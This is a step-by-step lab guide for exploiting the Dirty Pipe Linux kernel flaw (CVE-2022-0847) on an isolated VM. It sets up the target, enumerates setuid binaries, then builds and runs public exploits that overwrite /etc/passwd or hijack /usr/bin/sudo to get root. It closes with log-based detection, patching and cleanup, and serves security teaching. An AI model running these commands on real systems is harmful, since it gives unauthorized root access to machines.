# Lab: Dirty Pipe privilege escalation (bare-metal / VM track)

A complete, start-to-finish exercise. You will set up the target VM, enumerate
it as a low-privilege user, escalate to root with CVE-2022-0847, capture the
root-only flag, and then analyze the evidence left behind.

**Time:** ~60–90 minutes · **Level:** introductory offensive security

> ⚠️ Keep this VM on an isolated (host-only or NAT) network. It is
> intentionally vulnerable. See [SECURITY.md](../SECURITY.md).

---

## Learning objectives

By the end you will be able to:

- Confirm whether a Linux kernel is vulnerable to a specific CVE.
- Compile and run a local privilege-escalation exploit.
- Explain what the exploit did to the system.
- Locate the attack in system and authentication logs.
- Describe how to remediate the vulnerability.

## Prerequisites

- A hypervisor: VMware Workstation/Player or VirtualBox.
- The lab OVA: <https://drive.google.com/drive/folders/1ANb-LaDyDZGe_ZivHizJ7Gqs2xRV9Dbk?usp=share_link>
- Comfort with a Linux terminal.

---

## Part 1 — Prepare the target

1. **Import the OVA.** In VMware: `File > Open`, select
   `Exploit-Target-Ubuntu-20-4.ova`, name the VM, choose a location, and import.
   In VirtualBox: `File > Import Appliance`.
2. **Set the network to host-only or NAT** *before* powering on. Do not bridge
   it onto your LAN.
3. **Boot and log in** with user `exploit`, password `exploit`.
4. **Confirm the kernel is vulnerable:**
   ```bash
   uname -r
   # e.g. 5.11.0-27-generic  -> in the vulnerable 5.8–5.16 range
   cat /etc/os-release
   ```
   If the kernel is below 5.8 or at a patched version (5.16.11 / 5.15.25 /
   5.10.102 or later), the exploit will not work — see
   [troubleshooting.md](troubleshooting.md).

## Part 2 — Provision the lab (Ansible)

The OVA has the exploit source but not the web server, lab users, or flag. Add
them with Ansible.

1. **Install Ansible and tooling.** From a terminal on the VM:
   ```bash
   # If you have this repo on the VM:
   cd "Bare Metal Setup - Rutgers Cyber Range/baremetal setup installer"
   chmod +x linux-installer.sh && ./linux-installer.sh
   ```
   Or fetch the repo first:
   ```bash
   sudo apt update && sudo apt install -y ansible unzip wget
   wget https://github.com/Zen-ctrl/Rutgers_Cyber_Range/archive/refs/heads/main.zip
   unzip main.zip
   cd Rutgers_Cyber_Range-main
   ```
2. **Run the playbook** (Debian/Ubuntu target):
   ```bash
   cd "Bare Metal Setup - Rutgers Cyber Range"
   ansible-playbook -i inventory.txt main_debian.yml
   ```
   (RHEL/Fedora target: use `main_redhat.yml`, then build the vulnerable kernel
   with `./kernel_change_4.8.sh` if needed.)

   This creates the `student01`–`student03` accounts (starter password `root`),
   installs Apache + PHP, and drops the root-only flag at
   `/var/www/restricted.txt` (`0640 root:root`).

3. **Prove the flag is out of reach for now.** Log in as a lab user and try:
   ```bash
   su - student01        # password: root
   cat /var/www/restricted.txt
   # Permission denied  <-- exactly what we expect
   id
   ```
   You are unprivileged. The whole point of the next part is to change that.

## Part 3 — Reconnaissance & enumeration

Before exploiting, practice looking around the way an attacker would.

```bash
# What is listening?
ss -tlnp            # or: sudo netstat -tlnp
# Web server present?
curl -s http://localhost/ | head
# Kernel & distro (your vuln check)
uname -a; cat /etc/os-release
# Interesting setuid binaries (potential targets)
find / -perm -4000 -type f 2>/dev/null
# Can we find the exploit source?
ls -la ~ ; locate -i dirtypipe 2>/dev/null
```

Write down: the kernel version, which services run, and which `setuid` binaries
exist (you will target one with `exploit-2`).

## Part 4 — Build the exploit

The OVA includes Alexis Ahmed's exploit scanner. If it is not already present,
clone it:

```bash
sudo apt install -y gcc git            # build tools
git clone https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits.git
cd CVE-2022-0847-DirtyPipe-Exploits
chmod +x compile.sh
./compile.sh
ls -l exploit-1 exploit-2              # compiled binaries
```

> **Understand what you are about to run.** Read
> [cve-2022-0847-dirtypipe.md](cve-2022-0847-dirtypipe.md) first. In short:
> `exploit-1` edits `/etc/passwd`; `exploit-2` overwrites a page of a `setuid`
> binary in the page cache. Both abuse the same pipe/page-cache bug.

## Part 5 — Exploit and capture the flag

**Exploit 1 — via `/etc/passwd`:**
```bash
./exploit-1
whoami        # expect: root
```
You now have a root shell. Capture the flag:
```bash
cat /var/www/restricted.txt
# RUCR{dirty_pipe_root_flag}
exit          # leave the root shell (you may need to exit twice)
```

**Exploit 2 — via a setuid binary:**
```bash
./exploit-2 /usr/bin/sudo
whoami        # expect: root
exit
```

Record how each method behaved and which was stealthier.

## Part 6 — Switch hats: detect the attack

Now play defender. The escalation left evidence.

```bash
# Authentication / session activity
sudo tail -n 50 /var/log/auth.log

# Did /etc/passwd change? (exploit-1 touches it)
sudo ls -l --time-style=full-iso /etc/passwd
sudo tail /etc/passwd

# Kernel / system messages around the time of the exploit
sudo dmesg | tail -n 40
sudo tail -n 50 /var/log/syslog

# When was the exploit binary built/run?
ls -l --time-style=full-iso ~/CVE-2022-0847-DirtyPipe-Exploits/exploit-*
```

Questions to answer:

1. What is the earliest log line that would make you suspect a local escalation?
2. `exploit-1` modifies `/etc/passwd` — would you have noticed without
   file-integrity monitoring? What tool would catch it automatically?
3. Dirty Pipe is a *local* exploit. Which of these logs would a network IDS
   never see, and why does that matter for detection strategy?

## Part 7 — Remediate

Describe (and, if you want, perform) the fix:

```bash
sudo apt update && sudo apt upgrade     # pull a patched kernel
sudo reboot
uname -r                                # confirm >= 5.15.25 / 5.16.11 / 5.10.102
```

Then re-run `./exploit-1` and confirm it now fails — the vulnerability is gone.

## Part 8 — Clean up

Power off and delete the VM, or revert to a pre-lab snapshot. Do not leave a
vulnerable box running on any shared network.

---

## Challenge extensions

- Set up `auditd` rules to alert on writes to `/etc/passwd` and on `execve` of
  files in a user's home directory, then re-run the attack and see the alerts.
- Add file-integrity monitoring (`aide`) and detect the `/etc/passwd` change.
- Write an incident-report timeline from the logs alone, as if you did not know
  the attack in advance.

See the [instructor guide](instructor-guide.md) for grading suggestions and the
flag values.
